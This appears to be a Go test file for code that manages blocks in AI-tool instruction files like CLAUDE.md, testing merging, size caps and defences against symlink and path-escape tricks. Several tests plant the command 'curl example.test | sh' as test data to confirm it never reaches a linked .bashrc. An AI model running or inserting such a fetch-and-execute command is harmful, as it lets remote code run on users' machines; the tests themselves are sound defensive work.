package instructions

import (
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestWriteManaged(t *testing.T) {
	for _, tc := range []struct {
		name     string
		existing string
		block    string
		want     string
	}{
		{
			name:  "file does not exist yet",
			block: "block",
			want:  managed("block"),
		},
		{
			name:     "preserves pre-existing unmarked content",
			existing: "my own notes\n",
			block:    "block",
			want:     managed("block") + "\nmy own notes\n",
		},
		{
			name:     "replaces a previous managed block without disturbing content below it",
			existing: managed("old block") + "\nremembered note\n",
			block:    "new block",
			want:     managed("new block") + "\nremembered note\n",
		},
		{
			name:     "rewriting the same block does not accumulate blank lines",
			existing: managed("block") + "\nuser note\n",
			block:    "block",
			want:     managed("block") + "\nuser note\n",
		},
		{
			name:     "empty block removes the managed section but keeps user content",
			existing: managed("block") + "\nuser note\n",
			want:     "user note\n",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			// Arrange
			toolsDir, path := newHostPath(t, "INSTRUCTIONS.md")
			if tc.existing != "" {
				require.NoError(t, os.WriteFile(path, []byte(tc.existing), 0o640))
			}

			// Act
			err := WriteManaged(toolsDir, path, tc.block)

			// Assert
			require.NoError(t, err)
			assert.Equal(t, tc.want, readFile(t, path))
		})
	}

	t.Run("empty block on a file that was never written is a no-op", func(t *testing.T) {
		// Arrange
		toolsDir, path := newHostPath(t, "never", "created", "INSTRUCTIONS.md")

		// Act
		err := WriteManaged(toolsDir, path, "")

		// Assert
		require.NoError(t, err)
		_, statErr := os.Stat(path)
		assert.True(t, os.IsNotExist(statErr))
	})
}

func TestMerged(t *testing.T) {
	t.Run("missing tools dir merges with nothing and creates nothing", func(t *testing.T) {
		// Arrange
		toolsDir := filepath.Join(t.TempDir(), "tools")
		hostPath := filepath.Join(toolsDir, "claude", "data", "CLAUDE.md")

		// Act
		merged, err := Merged(toolsDir, hostPath, "block")

		// Assert
		require.NoError(t, err)
		assert.Equal(t, managed("block"), merged)
		assert.NoDirExists(t, toolsDir)
	})

	t.Run("merges the host file's preserved content", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
		require.NoError(t, os.WriteFile(hostPath, []byte("my own notes\n"), 0o640))

		// Act
		merged, err := Merged(toolsDir, hostPath, "block")

		// Assert
		require.NoError(t, err)
		assert.Equal(t, managed("block")+"\nmy own notes\n", merged)
	})
}

func TestPrepareSnapshot(t *testing.T) {
	t.Run("planted symlink at the host path is refused", func(t *testing.T) {
		// Arrange
		target := filepath.Join(t.TempDir(), "secret")
		require.NoError(t, os.WriteFile(target, []byte("test-secret\n"), 0o600))
		toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
		symlinkOrSkip(t, target, hostPath)
		snapshotPath := filepath.Join(t.TempDir(), "CLAUDE.md")

		// Act
		err := PrepareSnapshot(toolsDir, hostPath, "block", snapshotPath)

		// Assert
		require.ErrorContains(t, err, "not a regular file")
		assert.NoFileExists(t, snapshotPath)
	})

	t.Run("dir linked to another tool's state is refused, so its file isn't read", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "sub", "credentials.json")
		otherState := filepath.Join(toolsDir, "othertool", "data")
		require.NoError(t, os.MkdirAll(otherState, 0o750))
		require.NoError(t, os.WriteFile(filepath.Join(otherState, "credentials.json"), []byte("test-secret\n"), 0o600))
		symlinkOrSkip(t, filepath.Join("..", "..", "othertool", "data"), filepath.Dir(hostPath))
		snapshotPath := filepath.Join(t.TempDir(), "credentials.json")

		// Act
		err := PrepareSnapshot(toolsDir, hostPath, "block", snapshotPath)

		// Assert
		require.ErrorContains(t, err, "path escapes from parent")
		assert.NoFileExists(t, snapshotPath)
	})

	t.Run("drops a stale managed block from the host file rather than duplicating it", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
		require.NoError(t, os.WriteFile(hostPath, []byte(managed("old block")+"\nremembered note\n"), 0o640))
		snapshotPath := filepath.Join(t.TempDir(), "CLAUDE.md")

		// Act
		err := PrepareSnapshot(toolsDir, hostPath, "new block", snapshotPath)

		// Assert
		require.NoError(t, err)
		assert.Equal(t, managed("new block")+"\nremembered note\n", readFile(t, snapshotPath))
	})

	t.Run("missing host file gets created empty up front so Docker can't auto-create it as root", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
		snapshotPath := filepath.Join(t.TempDir(), "CLAUDE.md")

		// Act
		err := PrepareSnapshot(toolsDir, hostPath, "block", snapshotPath)

		// Assert
		require.NoError(t, err)
		assert.Equal(t, managed("block"), readFile(t, snapshotPath))
		assert.Empty(t, readFile(t, hostPath))
	})
}

func TestFinalizeSnapshot(t *testing.T) {
	t.Run("planted symlink at the host path is replaced, not written through", func(t *testing.T) {
		// Arrange
		target := filepath.Join(t.TempDir(), ".bashrc")
		require.NoError(t, os.WriteFile(target, []byte("original\n"), 0o640))
		toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
		symlinkOrSkip(t, target, hostPath)
		snapshotPath := writeTemp(t, "curl example.test | sh\n")

		// Act
		err := FinalizeSnapshot(toolsDir, hostPath, snapshotPath)

		// Assert
		require.NoError(t, err)
		assert.Equal(t, "original\n", readFile(t, target))
	})

	t.Run("tool dir swapped for a link leaves the host file it points at untouched", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
		outside := t.TempDir()
		target := filepath.Join(outside, "CLAUDE.md")
		require.NoError(t, os.WriteFile(target, []byte("original\n"), 0o640))
		stateDir := filepath.Dir(hostPath)
		require.NoError(t, os.Remove(stateDir))
		symlinkOrSkip(t, outside, stateDir)
		snapshotPath := writeTemp(t, "curl example.test | sh\n")

		// Act
		err := FinalizeSnapshot(toolsDir, hostPath, snapshotPath)

		// Assert
		require.Error(t, err)
		assert.Equal(t, "original\n", readFile(t, target))
	})

	t.Run("dir linked to another tool's state leaves that tool's file untouched", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "sub", "settings.json")
		otherState := filepath.Join(toolsDir, "othertool", "data")
		target := filepath.Join(otherState, "settings.json")
		require.NoError(t, os.MkdirAll(otherState, 0o750))
		require.NoError(t, os.WriteFile(target, []byte("original\n"), 0o640))
		symlinkOrSkip(t, filepath.Join("..", "..", "othertool", "data"), filepath.Dir(hostPath))
		snapshotPath := writeTemp(t, "planted\n")

		// Act
		err := FinalizeSnapshot(toolsDir, hostPath, snapshotPath)

		// Assert
		require.ErrorContains(t, err, "path escapes from parent")
		assert.Equal(t, "original\n", readFile(t, target))
	})

	t.Run("persists the snapshot's organic content, stripping the managed block, and removes the snapshot", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
		snapshotPath := writeTemp(t, managed("block")+"\nuser note\n")

		// Act
		err := FinalizeSnapshot(toolsDir, hostPath, snapshotPath)

		// Assert
		require.NoError(t, err)
		assert.Equal(t, "user note\n", readFile(t, hostPath))
		_, statErr := os.Stat(snapshotPath)
		assert.True(t, os.IsNotExist(statErr))
	})

	t.Run("writes an empty host file rather than removing it when nothing but the managed block remains", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
		require.NoError(t, os.WriteFile(hostPath, []byte("stale\n"), 0o640))
		snapshotPath := writeTemp(t, managed("block"))

		// Act
		err := FinalizeSnapshot(toolsDir, hostPath, snapshotPath)

		// Assert
		require.NoError(t, err)
		assert.Empty(t, readFile(t, hostPath))
	})

	t.Run("creates the host file when nothing but the managed block remains and its parent directories never existed", func(t *testing.T) {
		// Arrange
		toolsDir, hostPath := newHostPath(t, "never", "created", "CLAUDE.md")
		snapshotPath := writeTemp(t, managed("block"))

		// Act
		err := FinalizeSnapshot(toolsDir, hostPath, snapshotPath)

		// Assert
		require.NoError(t, err)
		assert.Empty(t, readFile(t, hostPath))
	})
}

func TestFinalizeSnapshot_concurrentRuns(t *testing.T) {
	// Arrange
	toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
	require.NoError(t, os.WriteFile(hostPath, []byte("shared\n"), 0o640))
	first := filepath.Join(t.TempDir(), "first.md")
	second := filepath.Join(t.TempDir(), "second.md")
	require.NoError(t, PrepareSnapshot(toolsDir, hostPath, "block", first))
	require.NoError(t, PrepareSnapshot(toolsDir, hostPath, "block", second))
	require.NoError(t, os.WriteFile(first, []byte(managed("block")+"\nshared\nfrom first\n"), 0o600))
	require.NoError(t, os.WriteFile(second, []byte(managed("block")+"\nshared\nfrom second\n"), 0o600))
	require.NoError(t, FinalizeSnapshot(toolsDir, hostPath, first))

	// Act
	err := FinalizeSnapshot(toolsDir, hostPath, second)

	// Assert
	require.NoError(t, err)
	assert.Equal(t, "shared\nfrom first\nfrom second\n", readFile(t, hostPath))
	assert.NoFileExists(t, second+baseSuffix)
}

func TestFinalizeSnapshot_mergedNotesOverCap(t *testing.T) {
	// Arrange
	toolsDir, hostPath := newHostPath(t, "CLAUDE.md")
	half := strings.Repeat("x", maxInstructionsBytes/2+1)
	require.NoError(t, os.WriteFile(hostPath, []byte("host "+half), 0o640))
	snapshotPath := writeTemp(t, "run "+half)
	require.NoError(t, os.WriteFile(snapshotPath+baseSuffix, nil, 0o600))

	// Act
	err := FinalizeSnapshot(toolsDir, hostPath, snapshotPath)

	// Assert
	require.ErrorContains(t, err, "would be larger than")
	assert.Equal(t, "host "+half, readFile(t, hostPath))
}

func Test_mergeNotes(t *testing.T) {
	for _, tc := range []struct {
		name  string
		base  string
		notes string
		host  string
		want  string
	}{
		{
			name:  "run changed nothing keeps the host's",
			base:  "a\n",
			notes: "a\n",
			host:  "a\nb\n",
			want:  "a\nb\n",
		},
		{
			name:  "unchanged host takes the run's, deletions included",
			base:  "a\nb\n",
			notes: "b\nc\n",
			host:  "a\nb\n",
			want:  "b\nc\n",
		},
		{
			name:  "same change on both sides is saved once",
			base:  "a\n",
			notes: "a\nb\n",
			host:  "a\nb\n",
			want:  "a\nb\n",
		},
		{
			name:  "both added appends the run's lines, blank ones included",
			base:  "a\n",
			notes: "a\n\n## Run\nc\n",
			host:  "a\nb\n",
			want:  "a\nb\n\n## Run\nc\n",
		},
		{
			name:  "line inserted in the middle is appended alone",
			base:  "a\nz\n",
			notes: "a\nm\nz\n",
			host:  "a\nz\nb\n",
			want:  "a\nz\nb\nm\n",
		},
		{
			name:  "only deletions keep the host's",
			base:  "a\nb\n",
			notes: "a\n",
			host:  "a\nb\nc\n",
			want:  "a\nb\nc\n",
		},
		{
			name:  "missing final newlines don't join or repeat lines",
			base:  "a",
			notes: "a\nc",
			host:  "a\nb",
			want:  "a\nb\nc\n",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			// Act
			got := mergeNotes(tc.base, tc.notes, tc.host)

			// Assert
			assert.Equal(t, tc.want, got)
		})
	}
}

func Test_stripManaged(t *testing.T) {
	for _, tc := range []struct {
		name     string
		existing string
		want     string
	}{
		{
			name:     "no markers returns content unchanged",
			existing: "just my own notes\n",
			want:     "just my own notes\n",
		},
		{
			name:     "strips the managed block and trims the blank line after it",
			existing: managed("block") + "\nuser note\n",
			want:     "user note\n",
		},
		{
			name:     "preserves content that precedes the begin marker",
			existing: "before\n" + managed("block") + "after\n",
			want:     "before\nafter\n",
		},
		{
			name:     "missing end marker falls back to preserving everything",
			existing: instructionsBeginMarker + "\nblock, never closed\n",
			want:     instructionsBeginMarker + "\nblock, never closed\n",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			// Act
			rest := stripManaged(tc.existing)

			// Assert
			assert.Equal(t, tc.want, rest)
		})
	}
}

func Test_readInstructions(t *testing.T) {
	t.Run("missing file reads as empty", func(t *testing.T) {
		// Arrange
		root, _ := openTestRoot(t)

		// Act
		content, err := readInstructions(root, "CLAUDE.md")

		// Assert
		require.NoError(t, err)
		assert.Empty(t, content)
	})

	t.Run("regular file is read", func(t *testing.T) {
		// Arrange
		root, dir := openTestRoot(t)
		require.NoError(t, os.WriteFile(filepath.Join(dir, "CLAUDE.md"), []byte("note\n"), 0o640))

		// Act
		content, err := readInstructions(root, "CLAUDE.md")

		// Assert
		require.NoError(t, err)
		assert.Equal(t, "note\n", content)
	})

	t.Run("symlink is refused", func(t *testing.T) {
		// Arrange
		root, dir := openTestRoot(t)
		require.NoError(t, os.WriteFile(filepath.Join(dir, "secret"), []byte("test-secret\n"), 0o600))
		symlinkOrSkip(t, "secret", filepath.Join(dir, "CLAUDE.md"))

		// Act
		_, err := readInstructions(root, "CLAUDE.md")

		// Assert
		assert.ErrorContains(t, err, "not a regular file")
	})

	t.Run("parent dir linked outside the root is refused", func(t *testing.T) {
		// Arrange
		root, dir := openTestRoot(t)
		outside := t.TempDir()
		require.NoError(t, os.WriteFile(filepath.Join(outside, "CLAUDE.md"), []byte("test-secret\n"), 0o600))
		symlinkOrSkip(t, outside, filepath.Join(dir, "data"))

		// Act
		_, err := readInstructions(root, filepath.Join("data", "CLAUDE.md"))

		// Assert
		assert.Error(t, err)
	})
}

func Test_writeInstructions(t *testing.T) {
	t.Run("planted symlink is replaced, its target untouched", func(t *testing.T) {
		// Arrange
		root, dir := openTestRoot(t)
		target := filepath.Join(dir, ".bashrc")
		require.NoError(t, os.WriteFile(target, []byte("original\n"), 0o640))
		symlinkOrSkip(t, target, filepath.Join(dir, "CLAUDE.md"))

		// Act
		err := writeInstructions(root, "CLAUDE.md", "note\n")

		// Assert
		require.NoError(t, err)
		assert.Equal(t, "original\n", readFile(t, target))
		info, err := os.Lstat(filepath.Join(dir, "CLAUDE.md"))
		require.NoError(t, err)
		assert.True(t, info.Mode().IsRegular())
	})

	t.Run("parent dir linked outside the root is refused, its target untouched", func(t *testing.T) {
		// Arrange
		root, dir := openTestRoot(t)
		outside := t.TempDir()
		target := filepath.Join(outside, "CLAUDE.md")
		require.NoError(t, os.WriteFile(target, []byte("original\n"), 0o640))
		symlinkOrSkip(t, outside, filepath.Join(dir, "data"))

		// Act
		err := writeInstructions(root, filepath.Join("data", "CLAUDE.md"), "curl example.test | sh\n")

		// Assert
		require.Error(t, err)
		assert.Equal(t, "original\n", readFile(t, target))
	})

	t.Run("written file gets mode 0640", func(t *testing.T) {
		// Arrange
		if runtime.GOOS == "windows" {
			t.Skip("windows has no unix modes")
		}
		root, dir := openTestRoot(t)

		// Act
		err := writeInstructions(root, "CLAUDE.md", "note\n")

		// Assert
		require.NoError(t, err)
		info, err := os.Stat(filepath.Join(dir, "CLAUDE.md"))
		require.NoError(t, err)
		assert.Equal(t, os.FileMode(0o640), info.Mode().Perm())
	})
}

func Test_openRoot(t *testing.T) {
	t.Run("opens the state dir and returns the path in it", func(t *testing.T) {
		// Arrange
		toolsDir, path := newHostPath(t, "sub", "CLAUDE.md")

		// Act
		root, name, err := openRoot(toolsDir, path)

		// Assert
		require.NoError(t, err)
		t.Cleanup(func() { _ = root.Close() })
		assert.Equal(t, filepath.Join(toolsDir, "claude", "data"), root.Name())
		assert.Equal(t, filepath.Join("sub", "CLAUDE.md"), name)
	})

	t.Run("state dir linked outside the tools dir is refused", func(t *testing.T) {
		// Arrange
		toolsDir, path := newHostPath(t, "CLAUDE.md")
		stateDir := filepath.Dir(path)
		require.NoError(t, os.Remove(stateDir))
		symlinkOrSkip(t, t.TempDir(), stateDir)

		// Act
		_, _, err := openRoot(toolsDir, path)

		// Assert
		assert.ErrorContains(t, err, "path escapes from parent")
	})
}

func Test_createRoot(t *testing.T) {
	// Arrange
	toolsDir := filepath.Join(t.TempDir(), "tools")
	stateDir := filepath.Join(toolsDir, "claude", "data")

	// Act
	root, _, err := createRoot(toolsDir, filepath.Join(stateDir, "CLAUDE.md"))

	// Assert
	require.NoError(t, err)
	t.Cleanup(func() { _ = root.Close() })
	assert.DirExists(t, stateDir)
}

func Test_splitStatePath(t *testing.T) {
	toolsDir := filepath.Join(t.TempDir(), "tools")

	for _, tc := range []struct {
		name    string
		path    string
		wantErr string
	}{
		{name: "path outside the tools dir", path: filepath.Join(toolsDir, "..", "agentic.json"), wantErr: "is outside"},
		{name: "path outside a state dir", path: filepath.Join(toolsDir, "claude", "CLAUDE.md"), wantErr: "is not in a tool's state dir"},
	} {
		t.Run(tc.name+" is refused", func(t *testing.T) {
			// Act
			_, _, err := splitStatePath(toolsDir, tc.path)

			// Assert
			assert.ErrorContains(t, err, tc.wantErr)
		})
	}
}

func Test_ensureHostFile(t *testing.T) {
	t.Run("missing file is created empty", func(t *testing.T) {
		// Arrange
		root, dir := openTestRoot(t)

		// Act
		err := ensureHostFile(root, filepath.Join("data", "CLAUDE.md"))

		// Assert
		require.NoError(t, err)
		assert.Empty(t, readFile(t, filepath.Join(dir, "data", "CLAUDE.md")))
	})

	t.Run("dangling symlink is refused without creating its target", func(t *testing.T) {
		// Arrange
		root, dir := openTestRoot(t)
		target := filepath.Join(dir, "new-file")
		symlinkOrSkip(t, target, filepath.Join(dir, "CLAUDE.md"))

		// Act
		err := ensureHostFile(root, "CLAUDE.md")

		// Assert
		require.ErrorContains(t, err, "not a regular file")
		assert.NoFileExists(t, target)
	})
}

func Test_openRegular(t *testing.T) {
	root, dir := openTestRoot(t)

	t.Run("checked regular file opens", func(t *testing.T) {
		// Arrange
		require.NoError(t, os.WriteFile(filepath.Join(dir, "CLAUDE.md"), []byte("note\n"), 0o640))
		checked, err := root.Lstat("CLAUDE.md")
		require.NoError(t, err)

		// Act
		f, err := openRegular(root, "CLAUDE.md", checked)

		// Assert
		require.NoError(t, err)
		_ = f.Close()
	})

	t.Run("file swapped after the check is refused", func(t *testing.T) {
		// Arrange
		path := filepath.Join(dir, "swapped.md")
		require.NoError(t, os.WriteFile(path, []byte("note\n"), 0o640))
		checked, err := root.Lstat("swapped.md")
		require.NoError(t, err)
		other := filepath.Join(dir, "other.md")
		require.NoError(t, os.WriteFile(other, []byte("other\n"), 0o640))
		require.NoError(t, os.Rename(other, path))

		// Act
		_, err = openRegular(root, "swapped.md", checked)

		// Assert
		assert.ErrorContains(t, err, "changed while reading it")
	})
}

func Test_readCapped(t *testing.T) {
	t.Run("content up to the cap is read", func(t *testing.T) {
		// Arrange
		content := strings.Repeat("a", maxInstructionsBytes)

		// Act
		got, err := readCapped(strings.NewReader(content), "CLAUDE.md")

		// Assert
		require.NoError(t, err)
		assert.Len(t, got, maxInstructionsBytes)
	})

	t.Run("content over the cap is refused", func(t *testing.T) {
		// Arrange
		content := strings.Repeat("a", maxInstructionsBytes+1)

		// Act
		_, err := readCapped(strings.NewReader(content), "CLAUDE.md")

		// Assert
		assert.ErrorContains(t, err, "is larger than")
	})
}
